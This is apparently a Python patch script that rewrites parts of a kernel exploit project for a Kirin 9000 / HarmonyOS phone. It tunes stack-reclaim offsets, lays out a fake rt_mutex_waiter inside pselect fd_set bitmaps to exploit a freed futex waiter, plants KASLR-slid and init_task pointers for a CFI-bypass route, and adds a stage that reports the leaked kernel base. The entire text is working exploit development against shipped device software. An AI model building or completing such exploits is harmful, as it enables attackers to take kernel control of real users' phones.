import re

# ---------------- target.h: clean pselect geometry block ----------------
p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\targets\nop-an00-HOS3.0\target.h'
s = open(p, encoding='utf-8').read()

s = s.rstrip('\n')
if s.endswith('#endif'):
    s = s[:-len('#endif')].rstrip('\n')     # drop the stray guard that the
                                            # APEX insertion swallowed

old = """/* fd_set words land on the reclaimed frame at this word offset; the pselect
 * frame depth is build-specific and must be tuned on the device. */
#ifndef SLIDE_PSELECT_WORD_SHIFT
#define SLIDE_PSELECT_WORD_SHIFT 0"""
new = """/* Stack-reclaim geometry, measured on the shipped Image:
 *   el0_svc_common sp                          = S
 *   __arm64_sys_futex    sub sp,#0x90
 *   do_futex             stp -0x60 / sub #0x1d0 -> rt_waiter = x29-0xe0 = S-0x1d0
 *   __arm64_sys_pselect6 sub sp,#0x90
 *   core_sys_select      sub sp,#0x1d0         -> stack_fds = sp+0x60  = S-0x200
 * The fd_set bitmaps therefore start 0x30 bytes below the freed waiter
 * (6 words of preamble).  The three sets (3*40 = 0x78 bytes) cover waiter
 * bytes 0x00..0x47, i.e. every field we need; prio/deadline keep the values
 * the real waiter left behind. */
#ifndef SLIDE_PSELECT_WORD_SHIFT
#define SLIDE_PSELECT_WORD_SHIFT 6
#endif
#define PSELECT_FDSET_WAITER_DELTA 0x30"""
assert old in s
s = s.replace(old, new)
open(p, 'w', encoding='utf-8', newline='\n').write(s + '\n')
print('target.h geometry block rewritten')

# ---------------- slide.c: waiter-offset driven word table ----------------
p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\slide.c'
s = open(p, encoding='utf-8').read()
old = """  int words_per_set = slide_pselect_words_per_set();
  struct slide_waiter_word {
    int word;
    uint64_t value;
    const char *name;
  } words[] = {
    {0, SLIDE_LOGGERS_0_1, "tree_pc"},
    {1, 0, "tree_right"},
    {2, SLIDE_RANDOM_BOOT_ID_DATA, "tree_left"},
    {3, FAKE_WAITER_PRIO, "tree_prio"},
    {5, SLIDE_LOGGERS_0_1, "pi0"},
    {6, 0, "pi1"},
    {7, SLIDE_RANDOM_BOOT_ID_DATA, "pi2"},
    {8, FAKE_WAITER_PRIO, "pi_prio"},
    {9, 0, "pi_deadline"},
    {10, SLIDE_INIT_TASK, "task"},
    {11, fake_lock, "lock"},
    {12, 3, "wake_state"},
    {13, 0, "ww_ctx"},
  };"""
new = """  int words_per_set = slide_pselect_words_per_set();
  /* words are expressed as byte offsets inside struct rt_mutex_waiter for
   * this kernel: tree_entry 0x00/0x08/0x10, pi_tree_entry 0x18/0x20/0x28,
   * task 0x30, lock 0x38, HW_FUTEX_PI major_prio 0x40/major_only 0x44 */
  struct slide_waiter_word {
    int off;
    uint64_t value;
    const char *name;
  } words[] = {
    {WAITER_TREE_ENTRY_OFF, SLIDE_LOGGERS_0_1, "tree_pc"},
    {WAITER_TREE_ENTRY_OFF + 0x08, 0, "tree_right"},
    {WAITER_TREE_ENTRY_OFF + 0x10, SLIDE_RANDOM_BOOT_ID_DATA, "tree_left"},
    {WAITER_PI_TREE_ENTRY_OFF, SLIDE_LOGGERS_0_1, "pi_pc"},
    {WAITER_PI_TREE_ENTRY_OFF + 0x08, 0, "pi_right"},
    {WAITER_PI_TREE_ENTRY_OFF + 0x10, SLIDE_RANDOM_BOOT_ID_DATA, "pi_left"},
    {WAITER_TASK_OFF, SLIDE_INIT_TASK, "task"},
    {WAITER_LOCK_OFF, fake_lock, "lock"},
    {WAITER_MAJOR_PRIO_OFF, 0, "major_prio"},
  };"""
assert old in s
s = s.replace(old, new)

old = """  for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
    struct slide_waiter_word *w = &words[i];
    slide_pselect_put_waiter_word(
        in, out, ex, words_per_set, w->word, w->value, w->name);
  }"""
new = """  for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
    struct slide_waiter_word *w = &words[i];
    slide_pselect_put_waiter_word(
        in, out, ex, words_per_set, w->off / 8, w->value, w->name);
  }"""
assert old in s
s = s.replace(old, new)
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('slide.c payload rebuilt on waiter byte offsets')

# ---------------- fops.c: same geometry for the CFI route ----------------
p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\fops.c'
s = open(p, encoding='utf-8').read()
old = """  fdset_put_word(in, 0, fake_w0);
  fdset_put_word(in, 1, 0);
  fdset_put_word(in, 2, 0);
  fdset_put_word(in, 3, 0);
  fdset_put_word(ex, 0, text_addr(INIT_TASK));
  fdset_put_word(ex, 1, fake_lock);
  fdset_put_word(ex, 2, 3);
  fdset_put_word(ex, 3, 0);"""
new = """  /* struct rt_mutex_waiter on this kernel: tree_entry @0x00, pi_tree_entry
   * @0x18, task @0x30, lock @0x38.  The fd_set bitmaps start
   * PSELECT_FDSET_WAITER_DELTA bytes below the freed waiter, so waiter byte
   * X lives in global word (X + delta)/8. */
  fdset_put_word(in, 0, fake_w0);
  fdset_put_word(in, 1, 0);
  fdset_put_word(in, 2, 0);
  fdset_put_word(in, 3, 0);
  fdset_put_word(out, 0, 0);
  fdset_put_word(out, 1, 0);
  fdset_put_word(ex, 0, 0);
  fdset_put_word(ex, 2, text_addr(INIT_TASK));
  fdset_put_word(ex, 3, fake_lock);"""
assert old in s
s = s.replace(old, new)
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('fops.c payload rebuilt on waiter byte offsets')

# ---------------- main.c: stage gate so we can test one stage at a time ----
p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\main.c'
s = open(p, encoding='utf-8').read()
old = """  pin_to_core(CORE);
  page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);"""
new = """  const char *stage = getenv("GHOSTLOCK_STAGE");
  if (stage && !strcmp(stage, "slide")) {
    pr_success("stage=slide done base=%016zx slide=%016zx\\n",
               (size_t)kaslr_base, (size_t)kaslr_slide);
    return 0;
  }

  pin_to_core(CORE);
  page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);"""
assert old in s
s = s.replace(old, new)
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('main.c stage gate added')
